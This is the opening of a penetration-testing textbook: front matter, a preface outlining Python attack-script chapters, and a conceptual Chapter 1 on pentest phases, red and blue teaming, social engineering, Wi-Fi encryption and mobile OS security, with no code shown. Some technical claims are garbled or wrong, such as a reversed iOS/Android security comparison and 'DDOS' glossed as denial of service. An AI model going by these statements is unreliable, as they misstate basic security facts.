![](images/cover.jpg)

![image](images/cover.jpg)

# Learn Penetration
Testing with
Python 3.x

![](images/line.jpg)

# *Perform Offensive Pentesting and Prepare Red
Teaming to Prevent Network Attacks and
Web Vulnerabilities*

![](images/line.jpg)

# Yehia Elghaly

![](images/logo.jpg)

[www.bpbonline.com](http://www.bpbonline.com)

**FIRST EDITION 2022**

**Copyright © BPB Publications, India**

**ISBN: 978-93-90684-915**

All Rights Reserved. No part of this publication may be reproduced, distributed or transmitted in any form or by any means or stored in a database or retrieval system, without the prior written permission of the publisher with the exception to the program listings which may be entered, stored and executed in a computer system, but they can not be reproduced by the means of publication, photocopy, recording, or by any electronic and mechanical means.

**LIMITS OF LIABILITY AND DISCLAIMER OF WARRANTY**

The information contained in this book is true to correct and the best of author’s and publisher’s knowledge. The author has made every effort to ensure the accuracy of these publications, but publisher cannot be held responsible for any loss or damage arising from any information in this book.

All trademarks referred to in the book are acknowledged as properties of their respective owners but BPB Publications cannot guarantee the accuracy of this information.

![](images/logo1.jpg)

[www.bpbonline.com](http://www.bpbonline.com/)

# Dedicated to

*My wife (Faten)*

*Father (Mamdouh), Mother and my brothers*

# About the Author

**Yehia Elghaly** has 8+ years of cyber offensive security filed currently holding a position as a senior penetration testing consultant and security researcher and Red Team lead in one of the cyber security firms in Dubai. Responsible for conducting penetration testing and red teaming activities in many sectors like (education, Governments, Oil and Gas, Energy, Banks, Transportations, construction, and so on) in many different countries. He executes over 100 engagements in different types of highly secured Environments like network, system, VOIB, Web, SCADA and Mobile applications.

Yehia Also Very Specialized When it comes to Social Engineering and Physical Security, he helped to raise security awareness to many private and government entities and also help many entities to review and enhance their physical security implementations

He was a Keynote speaker at many conferences like QuBit conference 2019 (Social engineering in the dark future), DefCamp conference 2017 (You Fail in SE If You Make Those Mistakes) & DefCamp 2016 (SE–Exploit by improvisation) – QuBit conference 2016 (Release your Pet Worm On Your In Infrastructure) – Middle east security summit 2015 (Social-Engineer-Art of Deceiving). He also published many articles in many Magazines like (Hackin9 Magazine, PenTest Magazine, and Security_Kaizen Magazine.

He is the author of many tools all of them written in Python like XSSYA V1-2 which is a very popular tool that targeting cross-site scripting vulnerability in different Methods and it has been added to many Linux Distro Like (Black-Arch – BugTraq) and also he is the author of BetWorm which he talked about it in QuBit conference 2016\. His name was added to many websites Hall of fame like PayPal - magento.com - marktplaats.nl and other websites. He holds many certifications in cybersecurity.

# About the Reviewers

**Tanuj Khare** has 15+ years of professional experience. He is Security Architect at PerkinElmer in the Informatics Cloud Services Division implementing Cyber Security Frameworks for Cloud Services, DevOps and was Principal IT Security Risk Manager at CA Technologies leading implementation of Platform Security, SecOps, IT audits and CSF Framework. He is a Senior Systems Engineer at Genpact.

Tanuj’s expertise is in Enterprise Security Architecture (ISO 27001), Security Governance and Compliance Management (ISO, PCI DSS, NIST), Security Strategy (NIST CSF, ISO 27001), Compliance Audits (CIS, PCI DSS, ISO 27001, SOX, NIST and COBIT), Enterprise and Information Risk Management (ISO 31000, NIST 800-30, ISO 27005), Security Project Management (Agile) and Cloud Security.

Tanuj is a CISA, ITIL Practitioner, CEH and B.E. (Information Technology), RGPV University, Bhopal and Diploma in Cyber Law, Mumbai Law College.

Tanuj is the Author of Apache tomcat 7 Essentials.

**Shruti Goel** is a technical writer at Adobe, where she works to strengthen customer experiences. A seasoned professional with rich experience in the fields of content development and software development, she has worked with the best in the industry, such as KPMG, EY, ESRI, etc. An ardent communicator, she graduated from the prestigious University of Delhi, and her thesis on sentiment analysis of social media content using Python earned her Masters of Science degree from Symbiosis. She has been writing, editing, debating, teaching, reciting, orating, composing, organizing and presenting since her school days, and continues to enthral her audiences at events. Although she writes codes in several languages, her heart lies with Python programming. When she is not writing, reading or speaking, Shruti spends most of her time tending to her garden, feeding stray animals and catching up on her favourite TV shows and movies. You can connect with her on **[https://in.linkedin.com/in/shrutigoeldusiu](https://in.linkedin.com/in/shrutigoeldusiu)**.

# Acknowledgement

This book was for my beloved Future wife (Faten), who gives me the power, care and the strength to complete this book; I love you more than words can say.

For my father (Mamdouh Elghaly) the publisher, the writer, and, my idol who I learn from him everything in my life.

From my Mother and my brothers who give me all the encouragement and love which make me who I am now.

I want to thank also (Sara H. Al Kosseiry) who make this book possible by reviewing and fixing language mistakes.

I also want to thanks all my friends in cyber security community who I learn from them every day.

# Preface

Red Teaming and penetration testing engagements nowadays are targeting dynamic environments that consist of many network devices and applications. Many of those applications and software’s are being built by the organization itself to serve their specific needs; also those applications have many users with different privileges. Those dynamic environments and custom applications/software need to be secured from external and internal threats.

Despite many security solutions being implemented in organizations and governments still external and internal breaches occurred. Which require those systems to be tested and monitored all the time, here comes the penetration testers, red teamers, and cyber security consultants, and many more roles.

Many of the main issues that penetration testers and red teams face are the existing scanner tools are not effective enough to detect vulnerabilities which those scanners are producing false or negative or positive vulnerabilities and also despite they are not effective to detect business logic vulnerabilities, and that require from the security consultant to create custom scripts to test specific a function in application with custom payload input. Also, engagement time is necessary as you must test many applications and devices in a limited time which those scripts are required to be automated.

There are many python scripts out there on the internet, but most of these scripts are written with Python version 2 which is still widely used and with the new moving to python version 3, it will be required using python3 scripts to address threats and bugs in different application and software.

The primary goal of this book is to address those issues by teaching you the necessary skills to create your custom scripts using Python3 that you can use in many areas in cyber security such as network, Wireless, Web applications, network monitoring, and, exploitation development. Also, the address will teach you how to create automated scripts which will save the engagement time and become more effective in addressing the current cyber security threats in your dynamic environment.

**[Chapter 1:](#c01.xhtml)** Start with an understanding of penetration testing and red teaming methodologies, and different famous tools being used, and moving to how to use python3 for beginners.

**[Chapter 2:](#c02.xhtml)** Understand types of cryptography and credentials attacks, and how to create python3 scripts in crack protected files, SHA1, MD5.

**[Chapter 3:](#c03.xhtml)** Start with an understanding of brute force techniques and then how to create python3 scripts to conduct brute force attacks on different services.

**[Chapter 4:](#c04.xhtml)** This chapter will be the key chapter to understand TCP/IP, UDP and Wireless packet headers and then how to create scripts that able to identify different services and check open ports.

**[Chapter 5:](#c05.xhtml)** This chapter will give you the ability to use different python network modules like SCAPY to create custom network packets, hiding data inside packets and, conduct network attacks.

**[Chapter 6:](#c06.xhtml)** This chapter will teach you how to monitor your network using python3 scripts like monitoring HTTP and DNS protocols and how to analyze PCAP files.

**[Chapter 7:](#c07.xhtml)** This chapter will start with an understanding of 802.11 Packet Header and understand of different Wireless attacks, then moving to how to use python3 in conduct Death Authentication attacks and scan and sniff Wireless SSID’s.

**[Chapter 8:](#c08.xhtml)** This chapter will show how to python3 in HTTP methods, analyze, and read HTTP response and extract web information’s such as links - images – document – images metadata and find hidden web directories

**[Chapter 9:](#c09.xhtml)** This chapter will focus on web applications attacks like creating python3 scripts for identifying and confirming cross site script (XSS), cross site trace (XST) Open redirect, also this chapter will show how to create scripts to identify web application firewalls (WAF’s) and how to bypass them.

**[Chapter 10:](#c10.xhtml)** This chapter will focus on exploitation development and will start with an understanding of (Intel CPU Architecture (x86), Windows Memory Structure, Big and Little Endian, and how to play with stack) moving to how to use python in fuzzing and create exploitation scripts.

# Downloading the code bundle
and coloured images:

Please follow the link to download the
***Code Bundle*** and the ***Coloured Images*** of the book:

# [https://rebrand.ly/d06f95](https://rebrand.ly/d06f95)

# Errata

We take immense pride in our work at BPB Publications and follow best practices to ensure the accuracy of our content to provide with an indulging reading experience to our subscribers. Our readers are our mirrors, and we use their inputs to reflect and improve upon human errors, if any, that may have occurred during the publishing processes involved. To let us maintain the quality and help us reach out to any readers who might be having difficulties due to any unforeseen errors, please write to us at :

**[errata@bpbonline.com](mailto:errata@bpbonline.com)**

Your support, suggestions and feedbacks are highly appreciated by the BPB Publications’ Family.

Did you know that BPB offers eBook versions of every book published, with PDF and ePub files available? You can upgrade to the eBook version at **[www.bpbonline.com](http://www.bpbonline.com)** and as a print book customer, you are entitled to a discount on the eBook copy. Get in touch with us at **[business@bpbonline.com](mailto:business@bpbonline.com)** for more details.

At **[www.bpbonline.com](http://www.bpbonline.com)**, you can also read a collection of free technical articles, sign up for a range of free newsletters, and receive exclusive discounts and offers on BPB books and eBooks.

# BPB is searching for authors like you

If you're interested in becoming an author for BPB, please visit [**www.bpbonline.com**](http://www.bpbonline.com/) and apply today. We have worked with thousands of developers and tech professionals, just like you, to help them share their insight with the global tech community. You can make a general application, apply for a specific hot topic that we are recruiting an author for, or submit your own idea.

The code bundle for the book is also hosted on GitHub at **[https://github.com/bpbpublications/Learn-Penetration-Testing-with-Python-3.x](https://github.com/bpbpublications/Learn-Penetration-Testing-with-Python-3.x)**. In case there's an update to the code, it will be updated on the existing GitHub repository.

We also have other code bundles from our rich catalog of books and videos available at **[https://github.com/bpbpublications](https://github.com/bpbpublications)**. Check them out!

# PIRACY

If you come across any illegal copies of our works in any form on the internet, we would be grateful if you would provide us with the location address or website name. Please contact us at [**business@bpbonline.com**](mailto:business@bpbonline.com) with a link to the material.

# If you are interested in becoming an author

If there is a topic that you have expertise in, and you are interested in either writing or contributing to a book, please visit [**www.bpbonline.com**.](http://www.bpbonline.com/)

# REVIEWS

Please leave a review. Once you have read and used this book, why not leave a review on the site that you purchased it from? Potential readers can then see and use your unbiased opinion to make purchase decisions, we at BPB can understand what you think about our products, and our authors can see your feedback on their book. Thank you!

For more information about BPB, please visit [**www.bpbonline.com**.](http://www.bpbonline.com/)

# [CHAPTER 1](#toc.xhtml_c01)

# [Start with Penetration Testing and Basic Python](#toc.xhtml_c01)

Nowadays, the need for cybersecurity is becoming a dire necessity due to the rise of cyber-attacks not only on an individual level but also on corporate and government levels. Cyber-attacks have become more sophisticated and harder to detect. Ethical hackers may have different skills and may have followed different paths, but they all share one common skill: programming.

In the first part of this chapter, we will learn about the different penetration testing methodologies in use nowadays. We will also learn about wireless and mobile applications penetration testing and red teaming activities. We will familiarize ourselves with different tools that are being used by ethical hackers.

If you are not familiar with the basics of Python programming; in the second part of this chapter, you will learn about the basics of Python programming and how to create your first program. If you already are a penetration tester, you can skip ahead to *[Chapter 2, Cracking with Python](#c02.xhtml)*, which will shed light on how to use Python in cracking.

**NOTE: The offensive tools and programming scripts you will learn in this book can be used only in your local environment. Using offensive tools in a live environment like companies requires written permission from the entity. Always remember that penetration testing without a permission from clients is illegal. Note: Tools and programming scripts in this book will be tested in a local environment. You need to set up your environment using virtualization as a first step, you can choose between VMWARE ([https://www.vmware.com/products/](https://www.vmware.com/products/)) or Oracle Virtual Box ([https://www.virtualbox.org](https://www.virtualbox.org)). In the second step, you need to download and install an updated KALI Linux on a virtual machine from ([https://www.kali.org/downloads/](https://www.kali.org/downloads/)). Also, you need to install Windows on a virtual machine preferably a Windows 7\. Make sure the two virtual machines are on the same IP range using (NAT or Bridged). If any other tools or software are required, they will be indicated when appropriate in the chapters.**

# [Structure](#toc.xhtml_s1a)

In this chapter, the following topics will be covered:

*   Introducing penetration testing
*   Different assessment methodologies
*   Wireless testing
*   Mobile application penetration testing
*   Penetration testing tools
*   Python variables
*   Python statements
*   Python operators
*   Python functions
*   Python classes

# [Objectives](#toc.xhtml_s2a)

When you complete the first part of this chapter, you will be able to understand different penetration testing methodologies and red teaming, you will also understand all the penetration testing phases. You will get practical knowledge on the most offensive tools being used these days by the ethical hackers.

When you complete the second part of this chapter, you will be writing your scripts using Python3 in which you get the required programming skills to write advanced scripts in the coming chapters.

# [Introducing Penetration Testing](#toc.xhtml_s3a)

Penetration testing, pen testing, or ethical hacking all refer to the process of testing a computer system, network, web application or wireless mobile applications to find security holes or vulnerabilities that may be abused by malicious users or criminals to gain unauthorized access to a system. Malicious users are not only external users, but can also be internal ones, or employees; many reported incidents were from inside organizations. Penetration testers use their skills to prove the existence of security holes in different systems so they can fix those security holes, and consequently, prevent access of attackers who may abuse them.

Penetration testers usually have the knowledge and the expertise that enables them to test different environments to discover security holes. This expertise and knowledge should contain at least one programming language which makes them not fully dependent on existing tools, and of course the deep knowledge of systems, networks, and web protocols.

However, knowing how to use different hacking tools and their limits and how they work in the background is necessary, as most systems that are being tested are in production, so any mistakes will affect the client’s business. In the end, you can write everything.

Penetration testers should have mixed knowledge of how to use existing tools and the ability to write his/her scripts and programs. Depending only on existing tools to discover vulnerabilities is not efficient, as we have recently seen many private and governmental entities being attacked successfully, despite penetration testing and red teaming assessments being carried out.

This is because many companies don't apply manual penetration testing that focuses on discovering vulnerabilities in application functionalities. Instead, they depend solely on vulnerability scanners that lead to inaccurate results and many false positives.

The only systems that are not tested during operation are SCADA which are systems that are being used in countries’ infrastructures. The rationale behind this is that any mistake or wrong packet is sent while testing it will cause a disaster; since SCADA systems control oil and gas operations, water and electricity, nuclear powers, vessels, and so on. Therefore, governments most of the time clone the operating system to allow the penetration testers to try to find potential vulnerabilities. Besides, updating and patching the vulnerabilities as well as the replacement of software or hardware is not easy as they require suspending certain production functions.

There are two types of penetration testing:

*   **Automated**: This is concerned with using different tools to discover existing vulnerabilities.
*   **Manual**: This is concerned with viewing the application manually without using the tools or scanners and trying to abuse the application's functionality. Usually, manual testing is used in web applications and source code review.

# [Exploits Writing](#toc.xhtml_s4a)

There is a common misunderstanding that penetration testers should be able to discover the **zero-day** vulnerability which is a type of vulnerability that has a zero-day patch (that is, the vendor doesn't know about its existence). Usually, this type of vulnerability costs thousands of dollars in the black market. Penetration testers don’t have to know how to discover zero-days simply because it takes a very long time to them on software or hardware. However, the pen tester must know about the basic reverse engineering and exploitation development. In certain companies and governments, exploit writers and reverse engineers are hired to create cyber weapons for the government.

A lot of penetration testers don’t discover zero-day vulnerabilities in client applications or networks simply because this requires lots of time and persistence. Usually, zero-day vulnerabilities are only discovered in governmental entities. They must know, however, how the memory works during a program's execution. They should also be aware of the assembly languages to understand how to read programs from the debuggers and manipulate CPU registers which are small storage systems that store the programs’ data during execution. We are going to talk about this in *[Chapter 10, Exploit Development with Python](#c10.xhtml)*.

# [The Origin of the Term Hacking](#toc.xhtml_s5a)

There is a huge misunderstanding about the term **hacking**. Hacking, in today's world, is related to criminal activities like stealing money, fraud, or destroying a company’s system. This is particularly the case in the media. However, if we look at hacking from a cyber-security perspective, we realize that it is related to attacking systems to prove they are being vulnerable or exploitable, which is partly correct, but not totally.

The term *hacking* came from MIT in 1955. It started with a group calling themselves *hackers* who edited and modified train models and elaborated miniature buildings. Hacking originally referred to understanding a system so deeply that you can modify it or add functions to it. It’s not only related to computers; a person who modified the mechanics of a car is known as a car hacker, for example. Returning to the cybersecurity domain, if we apply the original meaning of the word *hacking*, we can see that penetration testers should fully understand how the application or system works, and then they will be able to find not only existing vulnerabilities but also logical ones. This is where the importance of manual penetration testing comes in handy.

# [Vulnerability Assessments](#toc.xhtml_s6a)

A **Vulnerability Assessment** (**VA**) is the process of identifying vulnerabilities and security holes in systems, networks, and applications. The difference between VAs and penetration testing is that in a VA, you only identify the existence of the vulnerability without taking any further steps. For example, let's say that we have an FTP server in a system that is vulnerable to remote code execution due to a version that hasn't been updated. In a VA, you would identify the vulnerability by the FTP version number, or you can identify vulnerabilities based on known vulnerabilities or CVE's like for example, the famous (CVE-2017-0144) which is the Eternal Blue vulnerability that target SMB protocol, but you don't exploit that vulnerability. In penetration testing, however, you would exploit that FTP server to gain access to the system. You might also carry out an escalation of privileges and hash dumping, or try to access other systems within the network, which is part of the post-exploitation process.

There is a misunderstanding that vulnerability assessments are carried out using only vulnerability scanners, which is inaccurate. Vulnerability scanners produce many false positives and false negatives. While they can provide a good starting point to indicate the most critical areas in a network, there are many blind spots that vulnerabilities scanners cannot see. There are also many different risk ratings in different vulnerabilities scanners. You may find that a vulnerability risk is rated as low in one scanner, but medium in another, so we follow the international risk rating like security vulnerability database/information source (CVE) or **Common Vulnerability Scoring System Version 3.0 Calculator** (**CVSS**) **[https://www.first.org/cvss/calculator/3.0](https://www.first.org/cvss/calculator/3.0)**. It is more important to consider the business risk and how it might affect the company.

# [Red Team Assessments](#toc.xhtml_s7a)

Red team assessments and penetration testing are almost the same, but they differ in their approach and their final goal. We know that penetration testing is a process that identifies and exploit vulnerabilities in the targeted system, network, or application. In penetration testing, you discover and exploit all the vulnerabilities that can be found on the target network, application, or the provided assets from the client. Also, you show how the exploitable vulnerabilities affect the client business and you show how far the target network/application or system is weak and needs to be patched or require mitigation.

In the penetration testing process, the client provides the pen tester with the targeted scope of IP address or applications to be tested. In other situations, the client asks the pen tester to search for the published services over the internet, and then confirm with the client what they have found.

In a red team assessment, however, the tester acts like a real criminal who wants to access a specific company, either through network access or physical access. Red teaming doesn't involve discovering all vulnerabilities, but instead one or a few that helps them to reach their goal. More methods are used during red teaming assessments, including social engineering, physical break-ins, bypassing monitoring systems, or attacking the internet wirelessly. In red teaming, there is no specific scope because the aim is simply to test the company's incident response and the effectiveness of the detection of any malicious actions.

# [Social Engineering](#toc.xhtml_s8a)

Social engineering is the art of manipulating people's behavior to gain information or unauthorized physical access. Social engineering is different from scamming. The emails you receive that offer you $1 million from the prince of Nigeria are scams, not examples of social engineering. Social engineering is a combination of psychology (including micro-expressions, colors and their effect on the subconscious, body, and eye language) and technology. It doesn't target stupidity, as many people think. Instead, it exploits ignorance or a lack of awareness. Without awareness, anyone can be vulnerable, simply because human minds have characteristics such as trust, helpfulness, the tendency to make false assumptions, curiosity, fear, ignorance, sympathy, and so on. Attackers tend to prefer using social engineering over directly attacking networks for three main reasons: the investment required is low, the potential returns are high, and the possibility of causing a lot of damage.

There are many types of social engineering attacks:

1.  **Phishing**: This is the most used technique of social engineering attack. With phishing, criminals create a blog or website that is like a company's website and then send that fake website to employees, asking them for money or passwords. Emails tend to be sent to employees only after a lot of information has been gathered about the company, including the behavior of the employees. Most recent ransomware attacks are based on phishing.

    Phishing takes place in one of these three forms:

    1.  **Request**: This is a type of email that is sent to you, asking you to send money offshore.
    2.  **Exploit**: This is a type of email that has an attached exploit that targets a specific application.
    3.  **Credentials**: This is a type of email that has a hyperlink asking you to enter passwords and usernames. This hyperlink tends to be a fake web page based on the victim's company or banking website.
2.  **Vishing**: This is a phishing attack but carried out over the phone instead of emails. The attackers call employees asking them for credentials or sensitive information.
3.  **Pretexting**: In this case, the attacker impersonates someone who works in a bank; a security guard, or a technical support attendant who is approaching the employee to fix or check on something.
4.  **Tailgating**: This involves following someone who is authorized to enter restricted areas.

In addition to the most common types of social engineering attack that are previously mentioned, there are many more:

![](images/Figure-1.1.jpg)

**Figure 1.1:** Phishing attack phases

As we can see in *[Figure 1.1](#c01.xhtml_fig1_1)*, phishing attacks go through four phases:

*   **Phase 1**: Gathering a company’s marketing database, employees' social media, online company websites, and clients.
*   **Phase 2**: Carefully selecting the most vulnerable targets; pretexting trusted individuals or company clients.
*   **Phase 3**: Sending emails to the selected targets manipulating their behaviors.
*   **Phase 4**: Receiving rewards, credentials, or sensitive information.

The main successful social engineering assessment is how far you gather information, the more we are using smart OSNIT the more we find vulnerable targets, which will deliver an accurate result.

# [Physical Assessments](#toc.xhtml_s9a)

Physical assessments are a part of red teaming assessments, and they have two types: active and passive:

*   **Active Physical Assessment**: This simply involves testing a company's incident response and detection effectiveness. The attacker tries to physically access a company's restricted areas without authorization, simulating a real criminal, and obtain sensitive documents or equipment. It also involves using social engineering to manipulate the employees. The methods that are primarily used in active physical assessments are pretexting, tailgating, and vishing.
    *   **SMS phishing**: Here, the attacker sends a mobile text to security guards from a trusted number to remove the protection of a restricted area.
*   **Passive Physical Security**: In this kind of assessment, the pen tester evaluates the premises physical security by walking through a building and trying to detect any CCTV blind spots which are areas that aren't covered by CCTV. The tester also detects the absence of human elements, such as a lack of security guards. There is no break-in involved in this kind of assessment; it's more of an audit of the psychical security status on the premises.

Inactive physical security the red team use social engineering techniques like (tailgating or pretexting) to break in into organizations since human is the main element you need to consider when you secure an organization physical security.

You can know more about social engineering and physical security through this link **[https://www.social-engineer.org/](https://www.social-engineer.org/)**.

# [Blue Team Assessments](#toc.xhtml_s10a)

The blue team is like the red team in their attempt to detect vulnerabilities. However, they do not exploit these vulnerabilities; their job is to defend and patch the vulnerabilities by identifying the most recent attack techniques used by malicious attackers. They are responsible for implementing defences such as an **Intrusion Prevention System** (**IPS**), an **Intrusion Detection System** (**IDS**), **Anti-Virus** (**AV**) protection, and a monitoring system so that they can detect any malicious activities inside the network. The blue team also uses security audit methods and monitoring logs. They apply **Denial of Service Attack** (**DDOS**) tests and hardening techniques.

# [Purple Team Assessments](#toc.xhtml_s11a)

The Purple Team works alongside blue and red teams to ensure the effectiveness of their activities and to ensure that they see the big picture of any company’s network. They make sure that the red team conducts all possible attack scenarios so that they can find any possible entry points into the network that could be exploited. They also work with the blue team to make sure they can detect the red team attacks through logs and monitoring. The purple team is also responsible for providing the employees with security awareness after analyzing the results from the red team assessment and ensuring that strong defences have been applied successfully by the blue team, which improves the threat detection capabilities.

# [Different Assessment Methodologies](#toc.xhtml_s12a)

There are many types of penetration testing. All are useful, depending on your business needs. In this section, we'll look at the purpose of each one of them:

![](images/Figure-1.2.jpg)

**Figure 1.2:** Different Assessment Methodologies

# [Black Box](#toc.xhtml_s13a)

In the real world, when attempting to attack a company, if criminals don't have access to a person inside the company, they start gathering all the possible information about the company over the internet using websites, online network devices, market customers, and the social media profiles of the employees. After gathering all this information, they start to discover all potential existing vulnerabilities to exploit them.

This is how the black box technique works. The pen testers don't have any prior information about the company’s assets, IPs, networks, applications, or system architecture; so, they must gather all required information on the internet. After that, they can start looking for any existing vulnerabilities. In some cases, sometimes the clients provide the targeted assets, like IP's or URL's, to the tester when they want to test only certain applications or systems, not all published assets, without providing any additional information about the type of environment of these assets.

# [Gray Box](#toc.xhtml_s14a)

In that case, the pen testers have limited knowledge about the targeted network, or they might have an account with low privileges on the targeted network or the targeted application. The purpose of a grey box is to test if the company is well-protected from internal malicious users. The pen testers’ goal might be to escalate their privileges and try to be a domain admin. Alternatively, they might have a low privilege on a specific application, and they might try to control the application with admin rights. The idea is to use these rights to gain access to the system that hosts the application to check the amount of damage an internal employee can cause to the company. The pen testers only have an Ethernet or WiFi connection and the scope assets.

# [White Box](#toc.xhtml_s15a)

In this case, the pen testers have full access to the application's source code, or the network architecture and they can see how the data is flowing. They aim to try to find potential weaknesses or damage that might happen if the data is leaked. This should give the company a clear vision of how the attacker will target different security layers.

In a white box assessment, the pen testers usually have domain admin privileges, as this allows them to find potential vulnerabilities in operating systems or network devices like switches or routers. The same method is applied in web applications. White box assessments are not limited to having credentials for a network or an application; sometimes you must do a source code review and try to find potential bugs in the source code.

# [Combined Box Testing](#toc.xhtml_s16a)

In a real-life scenario, many clients ask for combined tests in phases over a limited period. For example, a client might ask the penetration tester to conduct black box testing for a certain scope, and then to conduct a grey box test on the same scope. The client might also want a social engineer test to be conducted parallel to the first phase, and a mobile application test during the second phase. From my experience, 75% of clients conduct combined tests.

# [Reverse Engineering Engagements](#toc.xhtml_s17a)

Reversing can be part of penetration testing, but it is much rarer today. This process will be discussed further in *[Chapter 10, Exploit Development with Python](#c10.xhtml)*. Reverse engineering involves converting the software to machine language and trying to find bugs that can lead to software protection being bypassed, such as serial checks or software activation processes. Reverse engineering is rare because it requires a long time to find a bug and requires a refined skill in assembly languages along with a very good understanding of CPU registers. It's also expensive to conduct reverse engineer engagement.

# [Penetration Testing Phases](#toc.xhtml_s18a)

Penetration testing has five phases to get effective results as shown in the following graph:

![](images/Figure-1.3.jpg)

**Figure 1.3:** Penetration Testing Phases

However, experienced penetration testers may not follow these phases in that sequence as they spend a long time testing different environments; they may start intelligence gathering and then jump to exploitation.

# [Intelligence Gathering](#toc.xhtml_s19a)

Information gathering or reconnaissance is the first phase of the penetration testing process that is focused on collecting information about the target website, network, or application. This information helps the pen-tester to understand the target and how it works.

There are two types of information gathering: passive and active. Passive information gathering involves gathering information about the target without using any tools that can be detected by the company, such as using Google to gather all sub-domains of a target or online files and emails. Inactive information gathering, the tester can use tools such as gathering open ports and services being used by the target.

# [Vulnerability Analysis](#toc.xhtml_s20a)

Vulnerability analysis is the second phase of penetration testing in which the pen-testers use tools to identify existing vulnerabilities on the target. Vulnerability analysis not only uses tools but also uses manual analysis which requires skill and experience from the pen testers.

# [Exploitation](#toc.xhtml_s21a)

In this phase, the penetration testers are trying to exploit the vulnerabilities they found in the previous phase, and gain access to the targeted network or application to prove the existence of the vulnerability.

# [Post-Exploitation](#toc.xhtml_s22a)

Once the attackers are inside the targeted network, they try to use post-exploitation. This involves trying to escalate privileges; obtain a highly privileged account on the system or collect saved passwords or other sensitive information that could lead to an attack on other systems or applications.

# [Reporting](#toc.xhtml_s23a)

Once the pen-testers have finished the **vulnerability assessment and penetration testing** (**VAPT**), they should put all the vulnerabilities that they discovered into one report so that the client can understand the potential risks in their network or application.

There are many different types of penetration testing reports, but there are a few common structures. The first structure is the executive summary which summarizes all the vulnerabilities that have been discovered, separated into the categories of a high, medium, and low risk. There are no technical details in the executive summary, as it is aimed at the management to understand the business risks. The executive summary also contains graphs and charts and shows the scope that has been tested and the methodology that has been used during the penetration testing process.

The second structure is the technical structure, which explains all the discovered vulnerabilities in detail. It targets the technical team and the developers so they can understand the risks and how to mitigate them. Each vulnerability mentioned in the technical structure must come with a description, the impact, the mitigation method, and the proof of concept which proves the existence of the vulnerability:

![](images/Figure-1.4.jpg)

**Figure 1.4:** Sample Penetration Testing Report

The final structure is an optional section from the offensive team that conducted the assessment. In this section, the offensive team may recommend certain actions based on their understanding of the system and the applications they have tested. It may also include points of strength that they have seen in the applications, the systems they have tested, and the hacking scenarios they tried but didn't work, so the client can understand the strengths and weaknesses of their environments.

# [Penetration Testing Types](#toc.xhtml_s24a)

# [Wireless Testing](#toc.xhtml_s25a)

Wireless access point testing is one of the most popular ways to access a network or an application. Through wireless entry points, hackers can exploit networks or applications and steal sensitive information. Recently, companies started to conduct Wi-Fi assessments to find any potential vulnerabilities, most of which are flaws in the Wi-Fi authentication mechanism. Internet Wireless has different types of authentication; each of which has a different exploitation technique. These three types are: **Wired Equivalent Privacy** (**WEP**), **Wi-Fi Protected Access** (**WPA**), Wi-Fi Protected Access II (**WPA2**) and **Wi-Fi Protected Access III** (**WPA3**)

# [WEP Encryption](#toc.xhtml_s26a)

When Internet wireless was invented in the early nineties, security was not a big concern. The encryption used was WEP which has a lot of weaknesses; simply because it uses **Rivest Cipher 4** (**RC4**) 64 bit for encryption. We can separate it to 24-bit for **initialization vectors** (**IVs**) to be random and 40-bit WEP key. WEP repeats the IVs every 6,000 frames; so, if the attackers can capture enough of the IVs, they can decipher the key.

# [WPA and WPA2 Encryption](#toc.xhtml_s27a)

802.11 wirelesses developed a new security standard which is **Wi-Fi Protected Access** (**WPA**) and **Wi-Fi Protected Access II** (**WPA2**). WPA uses a **pre-shared key** (**PSK**), which is based on the **Temporal Key Integrity Protocol** (**TKIP**). On the enterprises’ level, authentication servers are used to generate keys and certificates which use a more stringent authentication (that is, **Extensible Authentication Protocol** (**EAP**)). WPA is also based on RC4.

WPA2, however, uses **Advanced Encryption Standards** (**AES**) and **Counter Mode CBC-MAC Protocol** (**CCMP**) for encryption as a replacement for RC4 and TKIP. Hackers use different methods to attack WPA and WPA2: word-list attacks or Evil Twin attacks. Wordlist attacks allow the hacker to crack the Wi-Fi authentication based on password lists. Evil Twin is simply a phishing scam that works by disabling the real users to connect to the real access point, and then creating a fake one but like the real access point with the same SSID name. The users, being tricked, authenticate on the fake access point, which allows the hacker to steal the Wi-Fi password.

**NOTE: Wi-Fi attacks will be explained in more detail in *[Chapter 7, Attacking Wireless with Python](#c07.xhtml)*.**

# [WPA3 Encryption](#toc.xhtml_s28a)

In January 2018, WPA3 was announced as a replacement for WPA2\. The new standards in WPA3 use 128-bit encryption for personal mode and 192-bit encryption for enterprises. It also uses **Simultaneous Authentication of Equals** (**SAE**) which replaces the PSK of WPA and WPA2\. WPA3 introduces new protection against brute force attacks, even if users have weak passwords, by using more robust password-based authentication. It limits the users' authentication attempts, which is highly efficient against brute force attacks, even if you choose a weak password. Of course, WPA3 offers more security for protecting the public or open Wi-Fi networks and other security standards.

# [Mobile Application Penetration Testing](#toc.xhtml_s29a)

The need for mobile applications is snowballing day after day due to the rapid development of smartphones. Meanwhile, criminals are abusing mobile applications to get access to corporate or government networks or steal users’ sensitive information or bank credentials. Not all mobile application developers care enough or have enough knowledge to secure their applications; that’s why testing mobile applications are essential. Before we understand how to carry out mobile application assessments and find security holes, we need to get a closer look at how different mobile operating systems work.

# [An Overview of iOS](#toc.xhtml_s30a)

IOS vulnerabilities are sold for millions of dollars in the black market for two reasons. Firstly, a significant number of rich and famous people, including business people and politicians, currently use iPhones. Secondly, the iOS security mechanism is much better than other mobile OS; so, finding a zero-day vulnerability is not easy. Let's take a look at the iOS security mechanisms. We would need an entire book on its own to cover every security feature that iOS has, but we'll look at a few of the most important ones here.

First of all, each iOS device has a **unique device key** (**UID**). The UID uses an **Acronym of Advanced Encryption Standard** (**AES)**-256-bit key which no software can read directly. For applications, iOS provides approval to run applications securely without affecting the system's integrity. When it comes to the network, iOS provides secure authentication and encryption. It also provides data protection technology to provide a high level of encryption of the user's data. Moreover, it has a key chain that is implemented as a single SQLite database stored on the file system. The iOS system has **Address Space Layout Randomization** (**ASLR**) protection to prevent code execution and sandboxing. The following figure shows the iOS architecture:

![](images/Figure-1.5.jpg)

**Figure 1.5:** iOS Architecture

# [An Overview of Android](#toc.xhtml_s31a)

Nowadays, Android is widely used in many smartphones, tablets, smart TVs, and digital cameras. Many people are focused on attacking the Android OS because of its widespread use. Almost every client nowadays produces applications, products, or services for both Android and iOS. There are fewer security features in iOS since Android is an open-source OS. The main security feature of Android is **Android Application Package** (**APK**) signing, which means that the application must be signed with a digital certificate. Sandboxing also exists on Android OS, so does unique UIDs. Let’s have a look at the Android architecture:

![](images/Figure-1.6.jpg)

**Figure 1.6:** Android Architecture

As you can see, we have the applications that users install on the smartphone.

